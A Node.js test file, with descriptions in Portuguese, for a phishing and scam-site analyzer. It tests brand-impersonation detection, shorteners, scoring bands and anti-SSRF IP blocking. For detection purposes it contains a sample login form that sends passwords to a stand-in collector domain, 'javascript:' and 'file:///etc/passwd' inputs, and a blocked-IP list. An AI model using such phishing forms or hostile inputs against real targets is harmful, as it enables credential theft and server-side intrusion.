'use strict';
const { test } = require('node:test');
const assert = require('node:assert/strict');
const { analyzeUrl, analyzePage, scoreSignals, normalizeInput, registrableDomain, validCnpj } = require('../lib/analyze');
const { isPrivateIp, isFakeIpRange, resolvePublic } = require('../lib/net');

const ids = (url) => analyzeUrl(normalizeInput(url)).signals.map((s) => s.id);
const scoreOf = (url) => scoreSignals(analyzeUrl(normalizeInput(url)).signals);

test('URL boa não gera sinais de risco fortes', () => {
  const { score, band } = scoreOf('https://www.exemplo.com.br/produto');
  assert.equal(band, 'low');
  assert.ok(score < 20, `score=${score}`);
});

test('domínio oficial da marca não é acusado de imitação', () => {
  assert.ok(!ids('https://www.nubank.com.br/login').includes('brand_impersonation'));
  assert.ok(!ids('https://www.amazon.com.br/ofertas').includes('brand_impersonation'));
});

test('imitação de marca em subdomínio é alto risco', () => {
  const found = ids('http://nubank.seguranca-verifique.xyz/login');
  assert.ok(found.includes('brand_impersonation'));
  assert.ok(found.includes('http_no_tls'));
  assert.equal(scoreOf('http://nubank.seguranca-verifique.xyz/login').band, 'high');
});

test('marca no domínio registrável diferente é detectada', () => {
  assert.ok(ids('https://nubank-atendimento.com/login').includes('brand_impersonation'));
  assert.ok(ids('https://loja-exemplo.com/mercadolivre/promo').includes('brand_in_path'));
});

test('encurtador conhecido é sinalizado', () => {
  assert.ok(ids('https://bit.ly/3abcXYZ').includes('shortener'));
  assert.ok(ids('https://cutt.ly/oferta').includes('shortener'));
});

test('IP, @, punycode, porta e subdomínios', () => {
  assert.ok(ids('http://192.168.0.1/login').includes('ip_host'));
  assert.ok(ids('https://banco.com@malicioso.xyz/').includes('embedded_credentials'));
  assert.ok(ids('https://xn--nubnk-9ta.com/').includes('punycode'));
  assert.ok(ids('https://exemplo.com:8080/').includes('custom_port'));
  assert.ok(ids('https://a.b.c.d.exemplo.com/').includes('many_subdomains'));
});

test('plataforma conhecida é informativa, não risco', () => {
  const { signals, platform } = analyzeUrl(normalizeInput('https://devferaboy.vercel.app'));
  assert.equal(platform, 'vercel.app');
  const s = signals.find((x) => x.id === 'platform_host');
  assert.equal(s.level, 'info');
  assert.equal(s.points, 0);
});

test('normalizeInput completa https e rejeita esquemas perigosos', () => {
  assert.equal(normalizeInput('exemplo.com').protocol, 'https:');
  assert.throws(() => normalizeInput('javascript:alert(1)'));
  assert.throws(() => normalizeInput('file:///etc/passwd'));
  assert.throws(() => normalizeInput(''));
});

test('domínio registrável com sufixo brasileiro', () => {
  assert.equal(registrableDomain('www.loja.com.br'), 'loja.com.br');
  assert.equal(registrableDomain('a.b.exemplo.com'), 'exemplo.com');
  assert.equal(registrableDomain('exemplo.com'), 'exemplo.com');
});

test('anti-SSRF: IPs privados/reservados são bloqueados', () => {
  for (const ip of ['127.0.0.1', '10.0.0.5', '172.16.1.1', '192.168.1.1', '169.254.169.254',
    '100.64.0.1', '0.0.0.0', '224.0.0.1', '::1', 'fe80::1', 'fd00::1', '::ffff:127.0.0.1']) {
    assert.equal(isPrivateIp(ip), true, ip);
  }
  for (const ip of ['8.8.8.8', '1.1.1.1', '93.184.216.34', '2606:2800:220:1:248:1893:25c8:1946']) {
    assert.equal(isPrivateIp(ip), false, ip);
  }
});

test('faixa fake-IP de proxy (198.18/15) é reconhecida à parte', () => {
  assert.equal(isFakeIpRange('198.18.41.34'), true);
  assert.equal(isFakeIpRange('198.19.0.1'), true);
  assert.equal(isFakeIpRange('198.20.0.1'), false);
  assert.equal(isFakeIpRange('8.8.8.8'), false);
  // continua sendo tratada como não-pública na validação direta
  assert.equal(isPrivateIp('198.18.41.34'), true);
});

test('anti-SSRF: localhost e IP privado são recusados antes de conectar', async () => {
  await assert.rejects(() => resolvePublic('localhost'), (e) => e.code === 'BLOCKED');
  await assert.rejects(() => resolvePublic('127.0.0.1'), (e) => e.code === 'BLOCKED');
  await assert.rejects(() => resolvePublic('192.168.0.10'), (e) => e.code === 'BLOCKED');
  await assert.rejects(() => resolvePublic('algo.local'), (e) => e.code === 'BLOCKED');
});

test('formulário de senha para outro domínio é alto risco', () => {
  const html = `<html><head><title>Login</title></head><body>
    <form action="https://coletor-malicioso.xyz/recebe" method="post">
      <input name="usuario"><input type="password" name="senha">
    </form></body></html>`;
  const { signals } = analyzePage(html, new URL('https://banco-falso.example/login'));
  assert.ok(signals.some((s) => s.id === 'form_cross_domain' && s.level === 'danger'));
});

test('formulário no mesmo domínio não é acusado', () => {
  const html = `<title>Entrar</title><form action="/login" method="post">
    <input type="password" name="senha"></form>`;
  const { signals } = analyzePage(html, new URL('https://exemplo.com/login'));
  assert.ok(!signals.some((s) => s.id === 'form_cross_domain'));
  assert.ok(signals.some((s) => s.id === 'sensitive_form'));
});

test('CNPJ válido, inválido e ausente em loja', () => {
  assert.equal(validCnpj('11.222.333/0001-81'), true);
  assert.equal(validCnpj('11.222.333/0001-82'), false);
  const loja = `<title>Loja</title><p>Comprar agora por R$ 99,90 no Pix. CNPJ 11.222.333/0001-81.
    Contato: loja@exemplo.com.br · (79) 99999-1234. Troca e devolução em 7 dias.</p>`;
  const { signals } = analyzePage(loja, new URL('https://loja.example/'));
  assert.ok(signals.some((s) => s.id === 'cnpj_found'));
  assert.ok(signals.some((s) => s.id === 'contact_found'));
  assert.ok(signals.some((s) => s.id === 'returns_mentioned'));

  const suspeita = `<title>Oferta</title><p>Comprar agora R$ 19,90. Pagar no Pix.</p>`;
  const s2 = analyzePage(suspeita, new URL('https://oferta.example/')).signals;
  assert.ok(s2.some((s) => s.id === 'cnpj_missing'));
  assert.ok(s2.some((s) => s.id === 'contact_missing'));
});

test('página que não é loja não é punida por falta de CNPJ/contato', () => {
  const { signals } = analyzePage('<title>Artigo</title><p>Texto informativo.</p>',
    new URL('https://blog.example/post'));
  assert.ok(signals.some((s) => s.id === 'cnpj_unknown' && s.points === 0));
  assert.ok(signals.some((s) => s.id === 'contact_unknown' && s.points === 0));
});

test('domínios de terceiros são listados', () => {
  const html = `<title>Site</title>
    <script src="https://cdn.outro.com/a.js"></script>
    <link href="https://fonts.googleapis.com/css2" rel="stylesheet">
    <img src="/local.png">`;
  const { info, signals } = analyzePage(html, new URL('https://exemplo.com/'));
  assert.deepEqual(info.thirdParty, ['cdn.outro.com', 'fonts.googleapis.com']);
  assert.ok(signals.some((s) => s.id === 'third_party'));
});

test('nota: faixas low/attention/high', () => {
  assert.equal(scoreSignals([{ points: 0 }]).band, 'low');
  assert.equal(scoreSignals([{ points: 19 }]).band, 'low');
  assert.equal(scoreSignals([{ points: 20 }]).band, 'attention');
  assert.equal(scoreSignals([{ points: 49 }]).band, 'attention');
  assert.equal(scoreSignals([{ points: 50 }]).band, 'high');
  assert.equal(scoreSignals([{ points: 500 }]).score, 100);
});
